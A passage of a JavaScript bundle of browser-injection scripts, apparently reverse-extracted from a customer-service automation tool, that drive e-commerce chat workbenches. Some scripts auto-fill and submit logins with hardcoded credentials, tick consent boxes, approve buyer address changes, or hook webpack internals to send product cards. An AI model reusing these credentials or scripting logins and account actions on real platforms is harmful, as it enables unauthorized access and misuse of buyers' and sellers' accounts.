 * vendor: 来自智客AI v3.0.75 的注入脚本（逆向提取，仅内部研究用）
 * 原始片段: 036-script.js (896 字符)
 * 分组: common
 * 由 scripts/vendorize.js 自动导入，请勿手工修改。
 */
(function(t){function v(e){if(!e)return false;var r=e.getBoundingClientRect(),s=getComputedStyle(e);return r.width>0&&r.height>0&&s.display!='none'&&s.visibility!='hidden';}function c(e){if(!v(e))return false;try{e.scrollIntoView({block:'center'});}catch(x){}try{e.dispatchEvent(new MouseEvent('mousedown',{bubbles:true,cancelable:true,view:window}));e.dispatchEvent(new MouseEvent('mouseup',{bubbles:true,cancelable:true,view:window}));}catch(x){}try{e.click();}catch(x){}return true;}function set(e,t){e.focus();var d=Object.getOwnPropertyDescriptor(HTMLTextAreaElement.prototype,'value');d&&d.set?d.set.call(e,t):e.value=t;e.dispatchEvent(new InputEvent('input',{bubbles:true,composed:true,data:t}));e.dispatchEvent(new Event('change',{bubbles:true}));}var a=Array.from(document.querySelectorAll('span.mark-note-text')).find(v);if(!c(a))return '0|no_remark_button';return '1|opened';})('替换内容')
    },
    function () {
      // common/037-script.js (origin: 037-script.js, 1515 chars)
      /*
 * vendor: 来自智客AI v3.0.75 的注入脚本（逆向提取，仅内部研究用）
 * 原始片段: 037-script.js (1515 字符)
 * 分组: common
 * 由 scripts/vendorize.js 自动导入，请勿手工修改。
 */
(function(t){
  function v(e){
    if(!e)return false;
    var r=e.getBoundingClientRect(),s=getComputedStyle(e);
    return r.width>0&&r.height>0&&s.display!='none'&&s.visibility!='hidden';
  }
  function set(e,t){
    e.focus();
    if(e.isContentEditable){
      document.execCommand('selectAll');
      document.execCommand('insertText',false,t);
    }else{
      var p=e.tagName=='TEXTAREA'?HTMLTextAreaElement.prototype:HTMLInputElement.prototype;
      var d=Object.getOwnPropertyDescriptor(p,'value');
      d&&d.set?d.set.call(e,t):e.value=t;
    }
    e.dispatchEvent(new InputEvent('input',{bubbles:true,composed:true,data:t}));
    e.dispatchEvent(new Event('change',{bubbles:true}));
  }
  function click(e){
    e.dispatchEvent(new MouseEvent('mousedown',{bubbles:true}));
    e.dispatchEvent(new MouseEvent('mouseup',{bubbles:true}));
    e.click();
  }
  var i=[...document.querySelectorAll('#jarvis-reply-textarea,textarea,[contenteditable="true"]')].find(v);
  if(!i)return '0|no_input';
  set(i,t);
  var b=[...document.querySelectorAll('button,[role="button"]')].find(function(e){
    return v(e)&&!/disabled/.test(e.className)&&/发送/.test(e.innerText||e.textContent||'');
  });
  if(b){click(b);return '1|button';}
  i.dispatchEvent(new KeyboardEvent('keydown',{key:'Enter',code:'Enter',which:13,keyCode:13,bubbles:true}));
  i.dispatchEvent(new KeyboardEvent('keyup',{key:'Enter',code:'Enter',which:13,keyCode:13,bubbles:true}));
  return '1|enter';
})('测试消息')
    },
    function () {
      // common/053-script.js (origin: 053-script.js, 1814 chars)
      /*
 * vendor: 来自智客AI v3.0.75 的注入脚本（逆向提取，仅内部研究用）
 * 原始片段: 053-script.js (1814 字符)
 * 分组: common
 * 由 scripts/vendorize.js 自动导入，请勿手工修改。
 */
(() => {
  const root = document.querySelector(".SessionListGroup-FolderSessions");
  if (!root) return null;

  const getFiber = el => {
    const key = Object.keys(el).find(k => k.startsWith("__reactFiber$"));
    return key ? el[key] : null;
  };

  const isSession = x =>
    x &&
    typeof x === "object" &&
    x.targetId != null &&
    (x.nickname || x.targetUserInfo || x.activeTime || x.lastMessage);

  const getSession = card => {
    let f = getFiber(card);
    let n = 0;

    while (f && n++ < 20) {
      const p = f.memoizedProps || {};

      if (isSession(p.session)) return p.session;
      if (isSession(p.targetSession)) return p.targetSession;
      if (isSession(p.item)) return p.item;
      if (isSession(p.data)) return p.data;

      for (const v of Object.values(p)) {
        if (isSession(v)) return v;
      }

      f = f.return;
    }

    return null;
  };

  const getFirstByGroup = groupName => {
    const group = [...root.querySelectorAll(".SessionListGroupItem")]
      .find(g => g.querySelector(".SessionListGroupItem-groupName")?.innerText.trim() === groupName);

    if (!group) return null;

    const card =
      group.querySelector(".SessionStarCard") ||
      group.querySelector(".SessionBaseCard");

    if (!card) return null;

    const session = getSession(card);
    const uid = session?.targetId ? String(session.targetId) : "";
    const nick =
      session?.nickname ||
      session?.targetUserInfo?.nickname ||
      session?.targetUserInfo?.name ||
      card.querySelector(".SessionBaseCard-topHeadName")?.innerText.trim() ||
      "";

    if (!uid) return null;

    return `${nick}//${uid}`;
  };

  return (
    getFirstByGroup("请在3分钟内回复") ||
    getFirstByGroup("已超时")
  );
})();
    },
    function () {
      // common/055-window..js (origin: 055-window..js, 3210 chars)
      /*
 * vendor: 来自智客AI v3.0.75 的注入脚本（逆向提取，仅内部研究用）
 * 原始片段: 055-window..js (3210 字符)
 * 分组: common
 * 由 scripts/vendorize.js 自动导入，请勿手工修改。
 */
(async function () {
  var GOODS_ID = "3923353029580"; // 改这里

  function sleep(ms) {
    return new Promise(function (r) { setTimeout(r, ms); });
  }

  function getWins() {
    var arr = [];
    function add(w) {
      try {
        if (w && arr.indexOf(w) < 0) arr.push(w);
      } catch (e) {}
    }
    function scan(w) {
      add(w);
      try { add(w.parent); } catch (e) {}
      try { add(w.top); } catch (e) {}
      try { add(w.document.querySelector("#__chat_sdk_iframe__")?.contentWindow); } catch (e) {}
      try {
        for (var i = 0; i < w.frames.length; i++) add(w.frames[i]);
      } catch (e) {}
    }
    scan(window);
    try { scan(window.top); } catch (e) {}
    return arr;
  }

  function getReq(w) {
    try {
      if (w.__ks_cs_req__ && w.__ks_cs_req__(79438)?.z?.getSingleton) {
        return w.__ks_cs_req__;
      }
    } catch (e) {}

    try {
      var keys = Object.keys(w).filter(function (k) {
        return k.indexOf("webpackChunk") === 0;
      });

      for (var i = 0; i < keys.length; i++) {
        var chunk = w[keys[i]];
        if (!chunk || typeof chunk.push !== "function") continue;

        var req;
        chunk.push([[Date.now() + "_get_req"], {}, function (r) { req = r; }]);

        try {
          if (req && req(79438)?.z?.getSingleton) {
            w.__ks_cs_req__ = req;
            return req;
          }
        } catch (e) {}
      }
    } catch (e) {}

    return null;
  }

  var sdk = null;
  var req = null;

  for (var n = 0; n < 80 && !sdk; n++) {
    var wins = getWins();
    for (var i = 0; i < wins.length; i++) {
      req = getReq(wins[i]);
      try {
        sdk = req && req(79438).z.getSingleton();
        if (sdk?.https?.post && sdk?.messageSender?.sendCommodityMsg) break;
        sdk = null;
      } catch (e) {
        sdk = null;
      }
    }
    if (!sdk) await sleep(100);
  }

  if (!sdk) throw new Error("没拿到 SDK，请确认控制台在快语客服 workbench 页面");

  var routeUd = new URLSearchParams(location.hash.slice(1)).get("ud");
  var session = sdk.store?.get?.("chatTargetSession");
  var buyerId = Number(routeUd || session?.targetId || sdk.invisibleChatUserId);

  if (!buyerId) throw new Error("没拿到当前会话 buyerId/ud");

  var pre = await sdk.https.post("/rest/app/tts/cs/card/preSendCommodity", {
    targetId: buyerId,
    commodityId: String(GOODS_ID)
  });

  var preCommodity = pre?.preCommodity || pre?.data?.preCommodity || pre?.data || pre;
  if (!preCommodity) {
    console.log("preSendCommodity raw =", pre);
    throw new Error("没拿到商品卡片数据");
  }

  var extra;
  try {
    extra = req(6257).pj(sdk);
  } catch (e) {
    console.warn("extra 生成失败，先尝试不带 extra 发送", e);
  }

  var payload = {
    targetType: 0,
    targetId: buyerId,
    content: Object.assign({}, preCommodity, preCommodity.commodity || {})
  };
  if (extra) payload.extra = extra;

  var res = await sdk.messageSender.sendCommodityMsg(payload);
  try { sdk.logSendMessage("goodsCard"); } catch (e) {}

  console.log("商品卡片已发送", {
    buyerId: buyerId,
    goodsId: GOODS_ID,
    res: res,
    pre: pre
  });

  return res;
})();
    },
    function () {
      // common/056-script.js (origin: 056-script.js, 902 chars)
      /*
 * vendor: 来自智客AI v3.0.75 的注入脚本（逆向提取，仅内部研究用）
 * 原始片段: 056-script.js (902 字符)
 * 分组: common
 * 由 scripts/vendorize.js 自动导入，请勿手工修改。
 */
(function(){
    // 遍历表格行
    let rows = document.querySelectorAll('.ant-table-tbody .ant-table-row');
    for(let row of rows){
        // 取账号昵称单元格文本
        let nameCell = row.querySelector('.ant-table-cell:first-child');
        if(!nameCell) continue;
        let name = nameCell.textContent.trim();
        if(name === "自己"){
            // 找到当前行的转移按钮
            let transferBtn = row.querySelector('button span');
            if(!transferBtn) return "0";
            let btn = transferBtn.closest('button');
            btn.focus();
            // 完整模拟鼠标事件
            btn.dispatchEvent(new MouseEvent('mousedown',{bubbles:true,view:window}));
            btn.dispatchEvent(new MouseEvent('mouseup',{bubbles:true,view:window}));
            btn.dispatchEvent(new MouseEvent('click',{bubbles:true,view:window}));
            return "1";
        }
    }
    return "0";
})();
    },
    function () {
      // common/057-script.js (origin: 057-script.js, 622 chars)
      /*
 * vendor: 来自智客AI v3.0.75 的注入脚本（逆向提取，仅内部研究用）
 * 原始片段: 057-script.js (622 字符)
 * 分组: common
 * 由 scripts/vendorize.js 自动导入，请勿手工修改。
 */
(function(){
    let items = document.querySelectorAll('.reasonItem');
    for(let item of items){
        let text = item.textContent.trim();
        if(text.includes("无原因直接转移")){
            let btn = item.querySelector('button');
            if(!btn) return "0";
            btn.focus();
            btn.dispatchEvent(new MouseEvent('mousedown',{bubbles:true,view:window}));
            btn.dispatchEvent(new MouseEvent('mouseup',{bubbles:true,view:window}));
            btn.dispatchEvent(new MouseEvent('click',{bubbles:true,view:window}));
            return "1";
        }
    }
    return "0";
})();
    },
    function () {
      // common/058-window..js (origin: 058-window..js, 498 chars)
      /*
 * vendor: 来自智客AI v3.0.75 的注入脚本（逆向提取，仅内部研究用）
 * 原始片段: 058-window..js (498 字符)
 * 分组: common
 * 由 scripts/vendorize.js 自动导入，请勿手工修改。
 */
window.switchIMConversation = function (targetId) {
  if (
    targetId === undefined ||
    targetId === null ||
    targetId === ""
  ) {
    throw new Error("targetId 不能为空");
  }

  const channel = window.Garfish?.channel;

  if (!channel || typeof channel.emit !== "function") {
    throw new Error("没有找到 Garfish.channel");
  }

  const userId = String(targetId);

  channel.emit("openConversation", {
    user_id: userId,
    securityUid: userId
  });

  return true;
};
    },
    function () {
      // common/073-window..js (origin: 073-window..js, 3315 chars)
      /*
 * vendor: 来自智客AI v3.0.75 的注入脚本（逆向提取，仅内部研究用）
 * 原始片段: 073-window..js (3315 字符)
 * 分组: common
 * 由 scripts/vendorize.js 自动导入，请勿手工修改。
 */
(() => {
  const SHOP_NAME = '千欣优选工厂';

  const sleep = ms => new Promise(r => setTimeout(r, ms));
  const norm = s => String(s || '').replace(/\s+/g, '').trim();

  function visible(el) {
    if (!el) return false;
    const r = el.getBoundingClientRect();
    const s = getComputedStyle(el);
    return r.width > 0 && r.height > 0 && s.display !== 'none' && s.visibility !== 'hidden';
  }

  function isScrollable(el) {
    if (!el || el === document.body || el === document.documentElement) return false;
    const s = getComputedStyle(el);
    return el.scrollHeight > el.clientHeight + 20 &&
      ['auto', 'scroll', 'overlay'].includes(s.overflowY);
  }

  function realClick(el) {
    if (!el) return false;

    el.scrollIntoView({ block: 'center', inline: 'center' });

    const r = el.getBoundingClientRect();
    const x = r.left + r.width / 2;
    const y = r.top + r.height / 2;

    const hit = document.elementFromPoint(x, y) || el;
    const target = hit.closest('button,a,[role="button"],[role="option"],li,[class*="item"],[class*="shop"]') || hit;

    ['pointerdown', 'mousedown', 'pointerup', 'mouseup', 'click'].forEach(type => {
      target.dispatchEvent(new MouseEvent(type, {
        bubbles: true,
        cancelable: true,
        clientX: x,
        clientY: y,
        view: window
      }));
    });

    return true;
  }

  function hasChooseShopPage() {
    return Array.from(document.querySelectorAll('body *'))
      .some(el => visible(el) && norm(el.innerText || el.textContent).includes('请选择店铺'));
  }

  function findShopRow() {
    const list = Array.from(document.querySelectorAll('body *'))
      .filter(el => {
        if (!visible(el)) return false;

        const text = norm(el.innerText || el.textContent);
        if (!text.includes(SHOP_NAME)) return false;

        // 关键：排除外层容器，只要最里面那一行
        const childHasSameText = Array.from(el.children || [])
          .some(child => norm(child.innerText || child.textContent).includes(SHOP_NAME));

        return !childHasSameText;
      });

    return list
      .sort((a, b) => {
        const ra = a.getBoundingClientRect();
        const rb = b.getBoundingClientRect();
        return (ra.width * ra.height) - (rb.width * rb.height);
      })[0];
  }

  function getScrollBoxes() {
    return Array.from(document.querySelectorAll('body *'))
      .filter(el => visible(el) && isScrollable(el))
      .sort((a, b) => b.clientHeight - a.clientHeight);
  }

  async function selectShop() {
    for (let i = 0; i < 120; i++) {
      if (!hasChooseShopPage()) {
        await sleep(500);
        continue;
      }

      const row = findShopRow();
      if (row) {
        row.scrollIntoView({ block: 'center', inline: 'center' });
        await sleep(300);
        realClick(row);
        console.log('已真实点击店铺行:', SHOP_NAME, row);
        return true;
      }

      const boxes = getScrollBoxes();

      if (boxes.length) {
        boxes.forEach(box => {
          box.scrollTop += Math.max(200, box.clientHeight * 0.8);
        });
      } else {
        window.scrollBy(0, 400);
      }

      await sleep(300);
    }

    console.log('没有找到店铺:', SHOP_NAME);
    return false;
  }

  selectShop();
})();
    },
    function () {
      // common/076-script.js (origin: 076-script.js, 3601 chars)
      /*
 * vendor: 来自智客AI v3.0.75 的注入脚本（逆向提取，仅内部研究用）
 * 原始片段: 076-script.js (3601 字符)
 * 分组: common
 * 由 scripts/vendorize.js 自动导入，请勿手工修改。
 */
(() => {
  const EMAIL = '856210';
  const PASSWORD = '201314';

  function norm(s) {
    return (s || '').replace(/\s+/g, '');
  }

  function sleep(ms) {
    return new Promise(r => setTimeout(r, ms));
  }

  function realClick(el) {
    if (!el) return false;
    const t = el.closest('button,a,label,[role="button"],div,span') || el;
    t.scrollIntoView({ block: 'center', inline: 'center' });
    ['pointerdown', 'mousedown', 'pointerup', 'mouseup', 'click'].forEach(type => {
      t.dispatchEvent(new MouseEvent(type, { bubbles: true, cancelable: true, view: window }));
    });
    if (typeof t.click === 'function') t.click();
    return true;
  }

  function setValue(el, value) {
    if (!el) return;
    const desc = Object.getOwnPropertyDescriptor(HTMLInputElement.prototype, 'value');
    if (desc && desc.set) desc.set.call(el, value);
    else el.value = value;
    el.dispatchEvent(new Event('input', { bubbles: true }));
    el.dispatchEvent(new Event('change', { bubbles: true }));
  }

  function findTextNode(text) {
    const walker = document.createTreeWalker(document.body, NodeFilter.SHOW_TEXT);
    let node;
    while ((node = walker.nextNode())) {
      if (norm(node.nodeValue).includes(norm(text))) return node;
    }
    return null;
  }

  function switchToEmail() {
    if (document.querySelector('input[name="email"]')) return true;

    const node = findTextNode('邮箱登录');
    if (!node) return false;

    let el = node.parentElement;
    for (let i = 0; el && i < 6; i++, el = el.parentElement) {
      realClick(el);
      if (document.querySelector('input[name="email"]')) return true;
    }

    return !!document.querySelector('input[name="email"]');
  }

  function fillForm() {
    const emailEl = document.querySelector('input[name="email"]');
    const passEl = document.querySelector('input[name="password"]');
    if (!emailEl || !passEl) return false;

    setValue(emailEl, EMAIL);
    setValue(passEl, PASSWORD);
    return true;
  }

  function checkAgree() {
    const textNode = findTextNode('登录即代表同意');
    if (!textNode) return false;

    let el = textNode.parentElement;
    for (let i = 0; el && i < 5; i++, el = el.parentElement) {
      const box = el.querySelector?.('input[type="checkbox"]');
      if (box && !box.checked) {
        realClick(box);
        box.click?.();
        if (box.checked) return true;
      }
    }

    const label = textNode.parentElement?.closest('label') || textNode.parentElement;
    if (label) realClick(label);

    const box = document.querySelector('input[type="checkbox"]');
    if (box && !box.checked) {
      realClick(box);
      box.click?.();
      box.dispatchEvent(new Event('input', { bubbles: true }));
      box.dispatchEvent(new Event('change', { bubbles: true }));
    }

    return !!box ? box.checked : true;
  }

  function clickLogin() {
    const btn =
      document.querySelector('#ecomLoginForm button[type="submit"]') ||
      Array.from(document.querySelectorAll('button')).find(el =>
        norm(el.innerText || el.textContent).includes('登录')
      );
    realClick(btn);
  }

  async function run() {
    for (let i = 0; i < 20; i++) {
      if (switchToEmail()) break;
      await sleep(300);
    }

    for (let i = 0; i < 20; i++) {
      if (fillForm()) break;
      await sleep(300);
    }

    for (let i = 0; i < 10; i++) {
      if (checkAgree()) break;
      await sleep(200);
    }

    await sleep(300);
    clickLogin();
  }

  run();
})();
    },
    function () {
      // common/087-script.js (origin: 087-script.js, 1930 chars)
      /*
 * vendor: 来自智客AI v3.0.75 的注入脚本（逆向提取，仅内部研究用）
 * 原始片段: 087-script.js (1930 字符)
 * 分组: common
 * 由 scripts/vendorize.js 自动导入，请勿手工修改。
 */
(async () => {
  const SEND = true;                      // ← 改成 true 才会真的发卡片给当前会话买家
  const GOODS_ID = '3552589825045599428';  // ← 要发别的商品就改这里

  const log = (...a) => console.log('%c[商品卡片验证]', 'color:#0a0', ...a);

  const reqs = [];
  for (const k of Object.keys(window)) {
    let v; try { v = window[k]; } catch (e) { continue; }
    if (!Array.isArray(v) || typeof v.push !== 'function') continue;
    let got = null;
    try { v.push([[('zk_goods_' + Date.now() + '_' + k)], {}, r => { got = r; }]); } catch (e) {}
    if (typeof got === 'function') reqs.push(got);
  }
  log('运行时数 =', reqs.length);

  // 按导出形状找: store(_2 + conversationsInfo) 和 im(有 sendGoodsCard)
  let im = null, store = null;
  for (const req of reqs) {
    let cache; try { cache = req.c; } catch (e) { continue; }
    if (!cache) continue;
    for (const id of Object.keys(cache)) {
      let ex; try { ex = cache[id] && cache[id].exports; } catch (e) { continue; }
      if (!ex) continue;
      [ex, ex.default].forEach(o => {
        if (!o || typeof o !== 'object') return;
        if (!im && o.im && typeof o.im.sendGoodsCard === 'function') im = o.im;
        if (!store && typeof o._2 === 'function') { let s = null; try { s = o._2(x => x); } catch (e) {} if (s && s.conversationsInfo) store = o; }
      });
    }
  }
  if (!im || !store) { log('没找到 im/store', !!im, !!store); return; }
  log('im.sendGoodsCard =', typeof im.sendGoodsCard, ' | store._2 =', typeof store._2);

  const cid = store._2(s => s.conversationsInfo.currentConversation?.id);
  log('当前会话 id =', cid || '(无, 先点开一个会话)');
  if (!cid) return;

  if (!SEND) { log('SEND=false: 只探测不发送。把 SEND 改成 true 就会真发卡片给上面这个会话的买家。'); return; }

  if (im.initialized) await im.initialized;
  await im.sendGoodsCard(cid, GOODS_ID, { messageExtra: { robot_recommend: '1' } });
  log('已发送 ✓  goodsId=' + GOODS_ID + '  conversationId=' + cid);
})();
    },
    function () {
      // common/088-script.js (origin: 088-script.js, 602 chars)
      /*
 * vendor: 来自智客AI v3.0.75 的注入脚本（逆向提取，仅内部研究用）
 * 原始片段: 088-script.js (602 字符)
 * 分组: common
 * 由 scripts/vendorize.js 自动导入，请勿手工修改。
 */
(function(){function vis(e){if(!e)return false;var r=e.getBoundingClientRect();return r.width>0&&r.height>0;}function clk(e){if(!e)return false;try{e.scrollIntoView({block:'center'});}catch(x){}var seq=['pointerdown','mousedown','pointerup','mouseup','click'];for(var i=0;i<seq.length;i++){try{e.dispatchEvent(new MouseEvent(seq[i],{bubbles:true,cancelable:true,view:window}));}catch(x){}}try{e.click();}catch(x){}return true;}var ic=document.querySelector('span.i-icon.i-icon-look-note')||document.querySelector('[class*=look-note]');if(!ic||!vis(ic))return '0|no_icon';clk(ic);return '1|clicked';})()
    },
    function () {
      // common/089-script.js (origin: 089-script.js, 559 chars)
      /*
 * vendor: 来自智客AI v3.0.75 的注入脚本（逆向提取，仅内部研究用）
 * 原始片段: 089-script.js (559 字符)
 * 分组: common
 * 由 scripts/vendorize.js 自动导入，请勿手工修改。
 */
(function(){function vis(e){if(!e)return false;var r=e.getBoundingClientRect();return r.width>0&&r.height>0;}function dg(s){var o='';for(var i=0;i<s.length;i++){var c=s.charCodeAt(i);if(c>=48&&c<=57)o=o+s.charAt(i);}return o;}var el=document.querySelector('[data-btm=d43705]');if(el&&vis(el)){var a=dg(String(el.innerText||el.textContent||''));if(a.length>=15)return a;}var sp=document.querySelectorAll('span,div');for(var k=0;k<sp.length;k++){if(!vis(sp[k]))continue;var b=dg(String(sp[k].innerText||''));if(b.length==19)return b;}return '0|no_order_id';})()
    },
    function () {
      // common/090-script.js (origin: 090-script.js, 1268 chars)
      /*
 * vendor: 来自智客AI v3.0.75 的注入脚本（逆向提取，仅内部研究用）
 * 原始片段: 090-script.js (1268 字符)
 * 分组: common
 * 由 scripts/vendorize.js 自动导入，请勿手工修改。
 */
(function(t){function vis(e){if(!e)return false;var r=e.getBoundingClientRect();return r.width>0&&r.height>0;}function clk(e){if(!e)return false;try{e.scrollIntoView({block:'center'});}catch(x){}var seq=['pointerdown','mousedown','pointerup','mouseup','click'];for(var i=0;i<seq.length;i++){try{e.dispatchEvent(new MouseEvent(seq[i],{bubbles:true,cancelable:true,view:window}));}catch(x){}}try{e.click();}catch(x){}return true;}function setv(e,v){try{e.focus();}catch(x){}try{var d=Object.getOwnPropertyDescriptor(HTMLTextAreaElement.prototype,'value');if(d&&d.set){d.set.call(e,v);}else{e.value=v;}}catch(x){try{e.value=v;}catch(y){}}try{e.dispatchEvent(new InputEvent('input',{bubbles:true,composed:true,data:v}));}catch(x){try{e.dispatchEvent(new Event('input',{bubbles:true}));}catch(y){}}try{e.dispatchEvent(new Event('change',{bubbles:true}));}catch(x){}return e.value===v;}var e=document.getElementById('textareaID');if(!e||!vis(e))return '0|no_textarea';var cur=e.value||'';var nv=cur?(cur+t):t;var ok=setv(e,nv);var f=document.getElementById('flag');if(f){var lb=f.querySelector('label:nth-child(6)');if(lb&&vis(lb)){var r=lb.querySelector('input[type=radio]');if(r){if(!r.checked)r.click();}else{clk(lb);}}}return (ok?'1':'0')+'|filled:'+nv.length;})('替换内容')
    },
    function () {
      // common/093-script.js (origin: 093-script.js, 412 chars)
      /*
 * vendor: 来自智客AI v3.0.75 的注入脚本（逆向提取，仅内部研究用）
 * 原始片段: 093-script.js (412 字符)
 * 分组: common
 * 由 scripts/vendorize.js 自动导入，请勿手工修改。
 */
(function(){let t='客服B组';let items=document.querySelectorAll('.item-PNMTBV,[data-qa-id=\"qa-transfer-customer\"]');for(let item of items){let n=item.querySelector('.name-SIiYae')||item.querySelector('.FFXROCoiaUvjhFOvSKwI')||item.querySelector('.N0Fv0iEB3RazkJkRgbnK');if(n&&n.innerText.trim()===t){item.dispatchEvent(new MouseEvent('click',{bubbles:true,cancelable:true,view:window}));return '1'}}return '0'})()
    },
    function () {
      // common/094-script.js (origin: 094-script.js, 518 chars)
      /*
 * vendor: 来自智客AI v3.0.75 的注入脚本（逆向提取，仅内部研究用）
 * 原始片段: 094-script.js (518 字符)
 * 分组: common
 * 由 scripts/vendorize.js 自动导入，请勿手工修改。
 */
(function(){
    let t='客服B组';
    let items=document.querySelectorAll('.item-PNMTBV,[data-qa-id="qa-transfer-customer"]');
    for(let item of items){
        // 移除不存在的 .name-SIiYae，只保留页面真实名称容器
        let n = item.querySelector('.FFXROCoiaUvjhFOvSKwI') || item.querySelector('.N0Fv0iEB3RazkJkRgbnK');
        if(n && n.innerText.trim() === t){
            item.dispatchEvent(new MouseEvent('click',{bubbles:true,cancelable:true,view:window}));
            return '1';
        }
    }
    return '0';
})()
    },
    function () {
      // common/095-script.js (origin: 095-script.js, 411 chars)
      /*
 * vendor: 来自智客AI v3.0.75 的注入脚本（逆向提取，仅内部研究用）
 * 原始片段: 095-script.js (411 字符)
 * 分组: common
 * 由 scripts/vendorize.js 自动导入，请勿手工修改。
 */
(function(){
    let key='客服B组';
    let list=document.querySelectorAll('[data-qa-id="qa-transfer-customer"]');
    for(let i=0;i<list.length;i++){
        let el=list[i];
        // 替换成页面真实class FFXROCoiaUvjhFOvSKwI
        let nameDom = el.querySelector('.GK0gS5rtYHTWUM_njUOQ');
        if(nameDom && nameDom.innerText.trim() === key){
            return '1';
        }
    }
    return '0';
})()
    },
    function () {
      // common/108-script.js (origin: 108-script.js, 828 chars)
      /*
 * vendor: 来自智客AI v3.0.75 的注入脚本（逆向提取，仅内部研究用）
 * 原始片段: 108-script.js (828 字符)
 * 分组: common
 * 由 scripts/vendorize.js 自动导入，请勿手工修改。
 */
setTimeout(function(){
    // 第一步：商品推荐
    let c = Array.from(document.querySelectorAll('li.bar-item')).find(t=>t.innerText.trim()==='商品推荐');
    c&&c.click();
    setTimeout(function(){
        // 第二步：浏览足迹
        let d = Array.from(document.querySelectorAll('div.one-category')).find(t=>t.innerText.trim()==='浏览足迹');
        d&&d.click();
        setTimeout(function(){
            // 第三步：最新订单
            let a = Array.from(document.querySelectorAll('li.bar-item')).find(t=>t.innerText.trim()==='最新订单');
            a&&a.click();
            setTimeout(function(){
                // 第四步：个人订单
                let b = Array.from(document.querySelectorAll('li.order-panel-second-bar')).find(t=>t.innerText.trim()==='个人订单');
                b&&b.click();
            },400);
        },400);
    },400);
},400)
    },
    function () {
      // common/113-script.js (origin: 113-script.js, 572 chars)
      /*
 * vendor: 来自智客AI v3.0.75 的注入脚本（逆向提取，仅内部研究用）
 * 原始片段: 113-script.js (572 字符)
 * 分组: common
 * 由 scripts/vendorize.js 自动导入，请勿手工修改。
 */
(() => {
  const hasAccountLogin = Array.from(document.querySelectorAll('button, div, span, a'))
    .some(el => {
      const text = (el.innerText || el.textContent || '').replace(/\s+/g, '');
      const rect = el.getBoundingClientRect();
      return text.includes('账号登录') && rect.width > 0 && rect.height > 0;
    });

  const hasLoginInput =
    !!document.querySelector('#usernameId') ||
    !!document.querySelector('#passwordId') ||
    !!document.querySelector('input[type="password"]');

  return hasAccountLogin || hasLoginInput ? '1' : '0';
})();
    },
    function () {
      // common/114-window..js (origin: 114-window..js, 1292 chars)
      /*
 * vendor: 来自智客AI v3.0.75 的注入脚本（逆向提取，仅内部研究用）
 * 原始片段: 114-window..js (1292 字符)
 * 分组: common
 * 由 scripts/vendorize.js 自动导入，请勿手工修改。
 */
(function () {
  var title = "买家申请修改为新地址";
  var agree = "同意修改";

  function finish(value) {
    value = String(value);
    window.__pddAddressResult = value;
    return value;
  }

  var titleEls = Array.from(document.querySelectorAll("*")).filter(function (el) {
    return el.offsetParent !== null &&
      el.textContent.trim() === title &&
      !Array.from(el.children).some(function (child) {
        return child.textContent.trim() === title;
      });
  });

  if (!titleEls.length) {
    return finish("0");
  }

  var titleEl = titleEls[titleEls.length - 1];
  var current = titleEl;
  var button = null;

  for (var i = 0; i < 20 && current; i++) {
    var buttons = Array.from(current.querySelectorAll(
      "button, [role='button'], a, div, span"
    ));

    button = buttons.find(function (el) {
      return el.offsetParent !== null &&
        el.textContent.trim() === agree &&
        !Array.from(el.children).some(function (child) {
          return child.textContent.trim() === agree;
        });
    });

    if (button) break;
    current = current.parentElement;
  }

  if (!button) {
    return finish("1");
  }

  try {
    button.click();
    return finish("2");
  } catch (e) {
    return finish("1");
  }
})()
    },
    function () {
      // common/115-script.js (origin: 115-script.js, 3228 chars)
      /*
 * vendor: 来自智客AI v3.0.75 的注入脚本（逆向提取，仅内部研究用）
 * 原始片段: 115-script.js (3228 字符)
 * 分组: common
 * 由 scripts/vendorize.js 自动导入，请勿手工修改。
 */
(async () => {
  const USER = '1856775';
  const PASSWORD = '******';
  const sleep = ms => new Promise(r => setTimeout(r, ms));

  function visible(el) {
    if (!el) return false;
    const r = el.getBoundingClientRect();
    const s = getComputedStyle(el);
    return r.width > 0 && r.height > 0 && s.display !== 'none' && s.visibility !== 'hidden';
  }

  function setValue(el, value) {
    el.focus();

    const setter = Object.getOwnPropertyDescriptor(HTMLInputElement.prototype, 'value')?.set;
    setter ? setter.call(el, value) : (el.value = value);

    el.dispatchEvent(new InputEvent('input', {
      bubbles: true,
      cancelable: true,
      inputType: 'insertText',
      data: value
    }));
    el.dispatchEvent(new Event('change', { bubbles: true }));
    el.dispatchEvent(new Event('blur', { bubbles: true }));
  }

  function realClick(el) {
    if (!el) return false;

    el.scrollIntoView({ block: 'center', inline: 'center' });

    const r = el.getBoundingClientRect();
    const x = r.left + r.width / 2;
    const y = r.top + r.height / 2;

    ['pointerdown', 'mousedown', 'pointerup', 'mouseup', 'click'].forEach(type => {
      el.dispatchEvent(new MouseEvent(type, {
        bubbles: true,
        cancelable: true,
        clientX: x,
        clientY: y,
        view: window
      }));
    });

    return true;
  }

  function clickAccountLogin() {
    const tabs = Array.from(document.querySelectorAll('button, div, span, a'))
      .filter(visible);

    const accountTab = tabs.find(el => {
      const text = (el.innerText || el.textContent || '').replace(/\s+/g, '');
      return text.includes('账号登录');
    });

    return realClick(accountTab);
  }

  function getUserInput() {
    return document.querySelector('#usernameId') ||
      Array.from(document.querySelectorAll('input'))
        .filter(visible)
        .find(el => el.type !== 'password' && el.type !== 'hidden');
  }

  function getPassInput() {
    return document.querySelector('#passwordId') ||
      Array.from(document.querySelectorAll('input'))
        .filter(visible)
        .find(el => el.type === 'password');
  }

  function getLoginButton() {
    const all = Array.from(document.querySelectorAll('button, div[class*="BTN"], span'))
      .filter(visible);

    return all.find(el => {
      const text = (el.innerText || el.textContent || '').replace(/\s+/g, '');
      return text === '登录';
    }) || document.querySelector('.BTN_outerWrapper_5-155-0.BTN_danger_5-155-0.BTN_large_5-155-0.BTN_outerWrapperBtn_5-155-0')
       || document.querySelector('.BTN_outerWrapper_5-95-0.BTN_danger_5-95-0.BTN_large_5-95-0.BTN_outerWrapperBtn_5-95-0');
  }

  clickAccountLogin();
  await sleep(800);

  const userEl = getUserInput();
  const passEl = getPassInput();

  if (!userEl || !passEl) return '0';

  setValue(userEl, USER);
  await sleep(300);

  setValue(passEl, PASSWORD);
  await sleep(500);

  if (userEl.value !== USER || passEl.value !== PASSWORD) return '0';

  const loginBtn = getLoginButton();
  if (!loginBtn) return '0';

  await sleep(800);
  realClick(loginBtn);

  return '1';
})();
    },
    function () {
      // common/120-window..js (origin: 120-window..js, 6833 chars)
      /*
 * vendor: 来自智客AI v3.0.75 的注入脚本（逆向提取，仅内部研究用）
 * 原始片段: 120-window..js (6833 字符)
